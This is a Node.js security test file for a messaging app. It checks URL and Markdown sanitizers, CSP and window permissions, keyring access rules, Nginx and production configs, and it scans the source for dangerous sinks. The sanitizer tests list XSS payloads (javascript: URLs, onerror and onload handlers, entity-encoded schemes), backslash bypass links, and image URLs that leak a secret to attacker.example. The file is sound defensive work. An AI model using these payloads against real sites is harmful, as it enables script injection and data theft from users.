import './_ts-resolver.mjs';
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const { renderMarkdownSafe, sanitizeUrl } = await import('../src/utils/markdown.ts');
const { resolveAssetUrl } = await import('../src/utils/runtime.ts');

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const repoRoot = path.resolve(__dirname, '../..');

function readRepoFile(rel) {
  return fs.readFileSync(path.join(repoRoot, rel), 'utf8');
}

test('Security Compliance [URL/XSS]: blocks protocol-relative // and WHATWG backslash /\\ bypasses', () => {
  const dangerous = [
    '//evil.example.com/phish',
    '/\\evil.example.com/phish',
    '/\\evil.example.com/leak.png',
    ' /\\evil.example.com',
    'javascript:alert(1)',
    'java\tscript:alert(1)',
    'vbscript:msgbox(1)',
    'data:text/html,<script>alert(1)</script>',
    'data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+',
    'file:///C:/Windows/System32/drivers/etc/hosts'
  ];

  for (const url of dangerous) {
    assert.equal(sanitizeUrl(url), null, `sanitizeUrl must reject: ${url}`);
    assert.equal(resolveAssetUrl(url), '', `resolveAssetUrl must reject: ${url}`);
  }

  // Safe URLs remain intact
  assert.equal(sanitizeUrl('/uploads/20261226/ok.png'), '/uploads/20261226/ok.png');
  assert.equal(sanitizeUrl('https://docs.example.com/a?x=1'), 'https://docs.example.com/a?x=1');
  assert.equal(resolveAssetUrl('/uploads/20261226/ok.png'), '/uploads/20261226/ok.png');
  assert.equal(resolveAssetUrl('data:image/png;base64,iVBORw0KGgo='), 'data:image/png;base64,iVBORw0KGgo=');
});

test('Security Compliance [Markdown]: blocks XSS, HTML entity evasion, /\\ links, and external image exfil', () => {
  const vectors = [
    '[click](/\\evil.example.com/steal)',
    '[click](&#106;avascript:alert(1))',
    '[click](java&#x0a;script:alert(1))',
    '<img src=x onerror=alert(1)>',
    '<svg/onload=alert(1)>',
    '![leak](https://attacker.example/pixel?secret=123)',
    '![leak](/\\attacker.example/pixel?secret=123)'
  ];

  for (const md of vectors) {
    const html = renderMarkdownSafe(md);
    assert.ok(!/<script\b/i.test(html), `Must not emit <script>: ${html}`);
    assert.ok(!/<svg\b/i.test(html), `Must not emit <svg>: ${html}`);
    assert.ok(!/<[a-z][^>]*\bon(?:error|load|click|mouseover)\s*=/i.test(html), `Must not emit executable event handler tag: ${html}`);
    assert.ok(!/href="javascript:/i.test(html), `Must not emit javascript href: ${html}`);
    assert.ok(!/href="\/\\/i.test(html), `Must not emit /\\ protocol-relative href: ${html}`);
    assert.ok(!/<img\s[^>]*attacker\.example/i.test(html), `Must not inline external images: ${html}`);
  }
});

test('Security Compliance [Tauri CSP & Capabilities]: enforces strict CSP and least-privilege secondary windows', () => {
  const tauriConf = JSON.parse(readRepoFile('im-web/src-tauri/tauri.conf.json'));
  const csp = tauriConf?.app?.security?.csp || '';
  assert.ok(csp.includes("default-src 'self'"), 'CSP must restrict default-src');
  assert.ok(csp.includes("script-src 'self'"), 'CSP must disallow unsafe-inline/unsafe-eval scripts');
  assert.ok(!csp.includes('unsafe-eval'), 'CSP must never allow unsafe-eval');
  assert.ok(csp.includes("object-src 'none'"), 'CSP must block plugins via object-src none');
  assert.ok(csp.includes("frame-ancestors 'none'"), 'CSP must block framing');
  assert.ok(csp.includes("base-uri 'self'"), 'CSP must lock base-uri');

  const secondaryCap = JSON.parse(readRepoFile('im-web/src-tauri/capabilities/secondary.json'));
  const secPerms = new Set(secondaryCap.permissions);
  assert.ok(!secPerms.has('updater:default'), 'Secondary windows must not have updater privilege');
  assert.ok(!secPerms.has('process:allow-restart'), 'Secondary windows must not restart app');
  assert.ok(!secPerms.has('notification:default'), 'Secondary windows must not send OS notifications');
  assert.ok(!secPerms.has('fs:default'), 'Secondary windows must not have raw fs access');
});

test('Security Compliance [Tauri Rust IPC]: keyring least-privilege, reserved device multi-dot guard, and orphan FD cleanup', () => {
  const libRs = readRepoFile('im-web/src-tauri/src/lib.rs');

  // 1. Keyring commands enforce per-window least privilege (only main can touch im_refresh_token; rtc-call denied E2EE keys)
  assert.ok(libRs.includes('fn validate_secure_secret_access(window_label: &str, key: &str)'));
  assert.ok(libRs.includes('window_label == "main"'));
  assert.ok(libRs.includes('window_label.starts_with("popout-")'));
  assert.match(libRs, /async fn store_secure_secret\s*\(\s*window:\s*WebviewWindow/);
  assert.match(libRs, /async fn read_secure_secret\s*\(\s*window:\s*WebviewWindow/);
  assert.match(libRs, /async fn delete_secure_secret\s*\(\s*window:\s*WebviewWindow/);

  // 2. Windows reserved device name check inspects first segment before first '.' (blocks CON.tar.gz / NUL.pdf.txt)
  assert.ok(libRs.includes("cleaned.split('.').next()"));

  // 3. Orphan download handles & .part files cleaned up on idle timeout and WindowEvent::Destroyed
  assert.ok(libRs.includes('DOWNLOAD_IDLE_TIMEOUT'));
  assert.ok(libRs.includes('cleanup_downloads_for_window'));
  assert.ok(libRs.includes('WindowEvent::Destroyed'));

  // 4. Atomic file creation + Windows Mark-of-the-Web + single-instance ordering
  assert.ok(libRs.includes('create_new(true)'));
  assert.ok(libRs.includes('Zone.Identifier'));
  const singleIdx = libRs.indexOf('tauri_plugin_single_instance::init');
  const healIdx = libRs.indexOf('pulseim-media-heal');
  assert.ok(singleIdx > 0 && healIdx > singleIdx);
});

test('Security Compliance [Deployment & Prod Config]: Nginx blocks internal/actuator, rate-limits /api/auth, and prod configs disable weak defaults', () => {
  const nginxConf = readRepoFile('deploy/nginx/pulseim.conf');
  assert.ok(nginxConf.includes('location ~ ^/(internal|actuator)(/|$)'), 'Nginx must block /internal and /actuator');
  assert.ok(nginxConf.includes('limit_req zone=pulseim_auth_rl'), 'Nginx must bind pulseim_auth_rl to /api/auth/');
  assert.ok(nginxConf.includes('location ^~ /api/auth/'), 'Nginx must declare /api/auth/ rate-limit location');
  assert.ok(nginxConf.includes('access_log off;'), 'Nginx /ws must suppress access_log to protect tickets');
  assert.ok(nginxConf.includes('Strict-Transport-Security'), 'Nginx must set HSTS header');
  assert.ok(nginxConf.includes('X-Content-Type-Options "nosniff"'), 'Nginx must set nosniff header');

  const serverProd = readRepoFile('im-server/src/main/resources/application-prod.yml');
  assert.ok(!serverProd.includes('im-agent-local-dev'), 'Prod config must never contain dev fallback secrets');
  assert.ok(serverProd.includes('dev-expose-email-code: false'));
  assert.ok(serverProd.includes('allow-demo-quick-login: false'));
  assert.ok(serverProd.includes('file-sign-required: ${IM_FILE_SIGN_REQUIRED:true}'));

  const gatewayProd = readRepoFile('im-gateway/src/main/resources/application-prod.yml');
  assert.ok(!gatewayProd.includes('im-agent-local-dev'));
  assert.ok(gatewayProd.includes('allow-legacy-query-token: false'));
});

test('Security Compliance [Frontend Source Hygiene]: zero dangerous DOM/code execution sinks', () => {
  const srcRoot = path.join(repoRoot, 'im-web/src');
  const violations = [];

  function walk(dir) {
    for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
      const full = path.join(dir, entry.name);
      if (entry.isDirectory()) {
        walk(full);
      } else if (/\.(ts|tsx)$/.test(entry.name)) {
        const text = fs.readFileSync(full, 'utf8');
        if (/\beval\s*\(/.test(text) || /\bnew\s+Function\s*\(/.test(text) || /document\.write\s*\(/.test(text)) {
          violations.push(path.relative(repoRoot, full));
        }
        // dangerouslySetInnerHTML is ONLY permitted in the two audited renderMarkdownSafe consumers
        if (text.includes('dangerouslySetInnerHTML')) {
          const base = path.basename(full);
          if (base !== 'MessageItem.tsx' && base !== 'AgentStreamCard.tsx') {
            violations.push(`Unexpected dangerouslySetInnerHTML in ${path.relative(repoRoot, full)}`);
          }
        }
      }
    }
  }

  walk(srcRoot);
  assert.deepEqual(violations, []);
});
